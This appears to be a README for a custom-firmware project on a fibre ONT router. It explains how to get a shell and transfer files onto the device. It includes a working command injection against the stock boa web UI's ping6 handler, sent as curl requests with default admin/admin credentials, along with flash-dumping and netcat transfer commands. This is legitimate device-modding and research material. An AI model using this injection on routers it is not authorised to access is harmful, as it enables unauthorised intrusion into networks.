# Access methods

## Initial access: boa formPing6 RCE (unauthenticated-to-authenticated)

The stock web UI (boa) has a classic command injection in the ping6 handler.
After logging in (default `admin`/`admin`, which the device accepts from LAN):

```
curl -c cj -b cj -X POST \
  --data-urlencode username=admin --data-urlencode password=admin \
  --data-urlencode challenge= --data-urlencode save=Login \
  --data-urlencode submit-url=/admin/login.asp \
  http://192.168.1.1/boaform/admin/formLogin

curl -c cj -b cj -X POST \
  --data-urlencode 'pingAddr=|(id) 1>&2' \
  http://192.168.1.1/boaform/formPing6
```

Command output comes back inside `<h4>...</h4>` in the response HTML. The
`1>&2` redirect matters: boa prints stderr into the response. Wrap multi-command
lines in `( ... )`. Semicolons work fine.

This channel is slow and awkward but enough to bootstrap everything else, and
it remains available in the custom firmware (boa is untouched) as a rescue path.

## Dumping the flash

Once you have any shell (dropbear in stock accepts password login once started
via the RCE, or use the RCE itself for small things):

```
cat /dev/mtdblock0 > /tmp/mtd0.bin   # repeat 0..7, transfer out
```

Sizes are small (total 16 MiB); over ssh `cat /dev/mtdblockN` streamed per
partition works fine.

## File transfer methods (hard-won knowledge)

Getting files *onto* the box is the crux of the whole project. In order of
preference:

### 1. reverse-push nc (best, used by tools/ont-flash-final)

Requires busybox built with `CONFIG_NC_SERVER` (the prebuilt binary in `bin/`
has it). Direction: the device listens, your relay host pushes — this works
even when the ONT sits behind a firewall/NAT that blocks all inbound traffic
towards the relay, because the TCP connection is initiated by the *relay*.

```
# on the ONT (foreground nc keeps the telnet session — and itself — alive):
/opt/bb/bin/busybox nc -l -p 18081 > /tmp/file

# on the relay host:
nc 192.168.1.1 18081 < file
```

This is binary-safe (nc-to-nc is raw TCP, not telnet protocol) and runs at
wire speed.

### 2. base64 through the telnet session (zero dependencies)

If you are stuck with the stock busybox (no nc server), encode the file as
wrapped base64 and feed it through the telnet session into a heredoc, then
decode on the box. **Caveat**: stock busybox has no base64 decoder either —
but once the custom firmware is in, `base64` is present. Wrap lines at 64 chars:
the tty/pty line limit silently truncates lines around 1023 bytes!

### 3. printf-lines (zero dependencies, works everywhere, slow)

`ash` builtin `printf` understands `\xHH` escapes including `\x00` and `\xff`
(verified). Encode the file as lines of

```
printf '\x68\x73\x71...' >> /tmp/payload.bin
```

200 binary bytes per line (~800 chars, under the tty line limit), stream the
lines into the telnet session, then use the assembled file. `build/encodeprintf.py`
does the encoding. Roughly 4x overhead plus slow shell line processing — a
3.3 MiB image took ~30 minutes. Use only if nc is impossible.

### 4. wget from a LAN http server

Trivial once the device can reach some LAN host — but note the ONT is often
plugged into the router's WAN zone where inbound traffic from the ONT is
firewalled. Check with `ping <host>` from the ONT first.

## Gotchas when scripting the telnet session

* **Background processes die with the session.** A `nc -l ... &` started in a
  telnet session gets killed when the shell exits (the `exit` command or
  connection close). Run the listener in the *foreground* of a session you keep
  open — the shell staying blocked in foreground nc is exactly what you want.
* **busybox nc deadlocks under bidirectional blast.** Streaming input into nc
  while lots of echo output flows back wedges it. Avoid the echo-flood pattern
  (it is what the printf-lines transport suffers from).
* Commands echo back with a `#` prompt — filter your output parsing
  accordingly, and never grep for marker strings that also appear in the
  command line itself (you will match the echo of the command, not its output).
